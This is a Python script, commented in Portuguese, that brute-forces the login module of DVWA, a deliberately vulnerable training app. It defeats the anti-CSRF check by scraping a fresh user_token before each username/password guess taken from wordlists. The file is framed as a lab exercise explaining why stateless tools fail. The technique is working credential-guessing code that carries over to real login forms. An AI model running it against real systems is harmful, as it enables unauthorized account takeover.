#!/usr/bin/env python3
# ==============================================================================
# Projeto: Brute Force no DVWA com bypass de proteção CSRF (user_token dinâmico)
# Autor: Erick Oliveira Ferrari (Zeta)
# Ambiente: Kali Linux -> VM alvo intencionalmente vulnerável (rede Host-Only)
#
# Objetivo didático:
#   Demonstrar por que ferramentas "stateless" como o Medusa (com cookie fixo)
#   falham nos níveis Medium/High do DVWA: a partir do nível Medium, cada
#   formulário de login/brute-force exige um token anti-CSRF (user_token) que
#   muda a cada requisição. Esse script extrai o token da página ANTES de cada
#   tentativa, simulando o comportamento de um navegador real.
#
# IMPORTANTE: não há credenciais nem IP padrão definidos no código. Informe
# sempre os valores da SUA VM de laboratório via argumentos de linha de
# comando (veja --help).
#
# Uso:
#   python3 dvwa_bruteforce_csrf.py --target <IP_ALVO> \
#       --dvwa-user <SEU_USUARIO> --dvwa-pass <SUA_SENHA> \
#       --users wordlists/users.txt --passwords wordlists/passwords.txt \
#       --level medium
#
# Dependências:
#   pip install requests beautifulsoup4
# ==============================================================================

import argparse
import sys
import time
from datetime import datetime

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Dependências ausentes. Instale com: pip install requests beautifulsoup4")
    sys.exit(1)


def get_csrf_token(session: requests.Session, url: str, field_name: str = "user_token") -> str | None:
    """Faz GET na página informada e extrai o valor do campo hidden do token anti-CSRF."""
    resp = session.get(url, timeout=10)
    soup = BeautifulSoup(resp.text, "html.parser")
    token_input = soup.find("input", {"name": field_name})
    if token_input and token_input.has_attr("value"):
        return token_input["value"]
    return None


def login_dvwa(session: requests.Session, base_url: str, user: str, password: str) -> bool:
    """Autentica na tela de login do DVWA, extraindo o user_token dinamicamente antes."""
    login_url = f"{base_url}/login.php"
    token = get_csrf_token(session, login_url)
    if not token:
        print("[!] Não foi possível extrair o user_token da página de login.")
        return False

    payload = {
        "username": user,
        "password": password,
        "user_token": token,
        "Login": "Login",
    }
    resp = session.post(login_url, data=payload, timeout=10)
    return "login.php" not in resp.url  # se saiu de login.php, autenticou


def set_security_level(session: requests.Session, base_url: str, level: str) -> None:
    """Ajusta o nível de segurança do DVWA (low/medium/high) via /security.php."""
    sec_url = f"{base_url}/security.php"
    token = get_csrf_token(session, sec_url)
    payload = {"security": level, "seclev_submit": "Submit"}
    if token:
        payload["user_token"] = token
    session.post(sec_url, data=payload, timeout=10)
    print(f"[+] Nível de segurança do DVWA ajustado para: {level}")


def brute_force_form(session: requests.Session, base_url: str, users: list[str],
                      passwords: list[str], evidence_path: str, delay: float) -> list[tuple[str, str]]:
    """
    Tenta cada combinação usuário/senha no módulo 'Brute Force' do DVWA,
    extraindo um novo user_token a cada tentativa (requisito do Medium/High).
    """
    brute_url = f"{base_url}/vulnerabilities/brute/"
    found = []

    with open(evidence_path, "w", encoding="utf-8") as log:
        log.write(f"# Log de brute force DVWA — {datetime.now().isoformat()}\n")

        for user in users:
            for pwd in passwords:
                token = get_csrf_token(session, brute_url)
                if not token:
                    msg = f"[!] Token não encontrado para tentativa {user}:{pwd} — pulando."
                    print(msg)
                    log.write(msg + "\n")
                    continue

                params = {
                    "username": user,
                    "password": pwd,
                    "Login": "Login",
                    "user_token": token,
                }
                resp = session.get(brute_url, params=params, timeout=10)

                if "Username and/or password incorrect" in resp.text:
                    status = "FALHA"
                elif "Welcome to the password protected area" in resp.text:
                    status = "SUCESSO"
                    found.append((user, pwd))
                else:
                    status = "INDEFINIDO"

                line = f"[{status}] usuário={user} senha={pwd}"
                print(line)
                log.write(line + "\n")

                if status == "SUCESSO":
                    # Pode remover este 'break' se quiser testar TODAS as combinações
                    # mesmo após o primeiro acerto (equivalente a não usar '-f' no Medusa).
                    break

                time.sleep(delay)  # evita derrubar o servidor / dar tempo de o token não expirar

    return found


def main():
    parser = argparse.ArgumentParser(
        description="Brute force no DVWA (Medium/High) com extração dinâmica de user_token CSRF."
    )
    parser.add_argument("--target", required=True, help="IP ou host do DVWA (sua VM de laboratório)")
    parser.add_argument("--dvwa-user", required=True, help="Usuário para login no DVWA (não é o alvo do brute force)")
    parser.add_argument("--dvwa-pass", required=True, help="Senha para login no DVWA")
    parser.add_argument("--users", required=True, help="Arquivo com lista de usuários (um por linha)")
    parser.add_argument("--passwords", required=True, help="Arquivo com lista de senhas (um por linha)")
    parser.add_argument("--level", default="medium", choices=["low", "medium", "high"],
                         help="Nível de segurança do DVWA a configurar antes do ataque")
    parser.add_argument("--delay", type=float, default=0.3, help="Atraso em segundos entre tentativas")
    parser.add_argument("--evidence", default=None, help="Caminho do arquivo de log de evidências")
    args = parser.parse_args()

    base_url = f"http://{args.target}/dvwa"
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    evidence_path = args.evidence or f"evidencias/dvwa_csrf_bruteforce_{timestamp}.log"

    with open(args.users, encoding="utf-8") as f:
        users = [line.strip() for line in f if line.strip()]
    with open(args.passwords, encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    session = requests.Session()

    print(f"[*] Autenticando no DVWA em {base_url} ...")
    if not login_dvwa(session, base_url, args.dvwa_user, args.dvwa_pass):
        print("[!] Falha no login do DVWA. Verifique usuário/senha/URL.")
        sys.exit(1)
    print("[+] Login realizado com sucesso.")

    set_security_level(session, base_url, args.level)

    print(f"[*] Iniciando brute force no módulo 'Brute Force' (nível {args.level})...")
    found = brute_force_form(session, base_url, users, passwords, evidence_path, args.delay)

    print(f"\n[+] Execução concluída. Log salvo em: {evidence_path}")
    if found:
        print("[+] Credenciais encontradas:")
        for user, pwd in found:
            print(f"    - {user}:{pwd}")
    else:
        print("[!] Nenhuma credencial válida encontrada na wordlist fornecida.")


if __name__ == "__main__":
    main()
